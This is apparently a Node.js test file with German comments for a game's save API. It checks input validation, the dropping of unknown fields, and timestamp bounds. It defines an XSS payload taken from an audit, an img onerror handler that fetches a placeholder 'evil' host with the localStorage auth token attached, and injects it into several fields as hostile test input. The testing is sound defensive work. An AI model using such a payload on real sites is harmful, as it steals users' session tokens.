// CT-N1: POST /api/game/save nimmt keine Strings in Zahlenfeldern an, verwirft unbekannte Felder; Profil liefert nur Zahlen.
const { startApp } = require('./helpers');
const test = require('node:test');
const assert = require('node:assert/strict');

const XSS = '"><img src=x onerror=fetch(`//evil/`+localStorage.astraforge_token)>';
let ctx;
let attacker;

test.before(async () => {
  ctx = await startApp();
  attacker = await ctx.createUser('attacker1');
});
test.after(() => ctx.close());

const validSave = () => ({
  version: 13,
  resources: { scrap: 10 },
  buildings: { intern: 1 },
  stats: { lifetime: 60, prestigeCount: 0, projectsBuilt: 0, xpEarned: 0, total: { scrap: 10 }, lastSave: Date.now() },
  techs: [],
  chronicle: 0,
  mainframeSlots: 3,
});

test('Angriff aus dem Audit: String in stats.projectsBuilt wird abgewiesen', async () => {
  const save = validSave();
  save.stats.projectsBuilt = XSS;
  const r = await ctx.api('POST', '/api/game/save', { token: attacker.token, body: { baseRevision: 0, gameData: save } });
  assert.equal(r.status, 400);
  const load = await ctx.api('GET', '/api/game/load', { token: attacker.token });
  assert.ok(!load.text.includes('<img'), 'XSS-Payload wurde gespeichert');
});

test('String in buildings / chronicle / mainframeSlots wird abgewiesen', async () => {
  for (const mutate of [
    (s) => { s.buildings.intern = XSS; },
    (s) => { s.chronicle = XSS; },
    (s) => { s.mainframeSlots = XSS; },
    (s) => { s.techs = [XSS]; },
  ]) {
    const save = validSave();
    mutate(save);
    // eigener Nutzer je Fall, damit das 8-s-Save-Cooldown nicht greift
    const u = await ctx.createUser(`atk${Math.random().toString(36).slice(2, 10)}`);
    const r = await ctx.api('POST', '/api/game/save', { token: u.token, body: { baseRevision: 0, gameData: save } });
    assert.equal(r.status, 400, JSON.stringify(r.json));
  }
});

test('gültiger Save wird gespeichert, unbekannte Felder verworfen', async () => {
  const u = await ctx.createUser('honest1');
  const save = { ...validSave(), injected: XSS };
  const r = await ctx.api('POST', '/api/game/save', { token: u.token, body: { baseRevision: 0, gameData: save } });
  assert.equal(r.status, 200, JSON.stringify(r.json));
  const load = await ctx.api('GET', '/api/game/load', { token: u.token });
  assert.equal(load.status, 200);
  assert.equal(load.json.gameData.stats.lifetime, 60);
  assert.ok(!('injected' in load.json.gameData));
});

test('Profil eines Alt-Saves mit Strings liefert nur Zahlen', async () => {
  const u = await ctx.createUser('legacy1');
  const legacy = JSON.stringify({ stats: { lifetime: XSS, projectsBuilt: XSS, expeditionsDone: XSS }, artifacts: XSS, colonies: [1, 2] });
  await new Promise((resolve, reject) => ctx.db.run('UPDATE users SET game_save = ? WHERE id = ?', [legacy, u.id], (e) => (e ? reject(e) : resolve())));
  const r = await ctx.api('GET', '/api/game/profile/legacy1');
  assert.equal(r.status, 200);
  assert.deepEqual(r.json, { username: 'legacy1', prestige: 0, totalScrap: 0, lifetime: 0, projects: 0, expeditions: 0, artifacts: 0, colonies: 2 });
});

// Fix-Welle 5, B5: stats.lastSave muss ein gültiger Zeitpunkt in [2020-01-01, jetzt + 5 min] sein. Ein Wert wie 1e300
// ließ vorher `new Date(...).toISOString()` in der Anti-Cheat-Prüfung im DB-Callback werfen (Prozessabsturz).
test('ungültiges stats.lastSave → 400, Server läuft weiter', async () => {
  const bad = [1e300, -1, 0, Date.UTC(2019, 11, 31), Date.now() + 10 * 60 * 1000, null, undefined];
  for (const lastSave of bad) {
    const u = await ctx.createUser(`ls${Math.random().toString(36).slice(2, 10)}`);
    const save = validSave();
    if (lastSave === undefined) delete save.stats.lastSave; else save.stats.lastSave = lastSave;
    const r = await ctx.api('POST', '/api/game/save', { token: u.token, body: { baseRevision: 0, gameData: save } });
    assert.equal(r.status, 400, `lastSave=${lastSave}: ${r.text}`);
  }
  const ok = await ctx.createUser('lastsaveok');
  const save = validSave();
  save.stats.lastSave = Date.now() + 60 * 1000;   // leichte Uhrabweichung ist erlaubt
  const r = await ctx.api('POST', '/api/game/save', { token: ok.token, body: { baseRevision: 0, gameData: save } });
  assert.equal(r.status, 200, r.text);
});
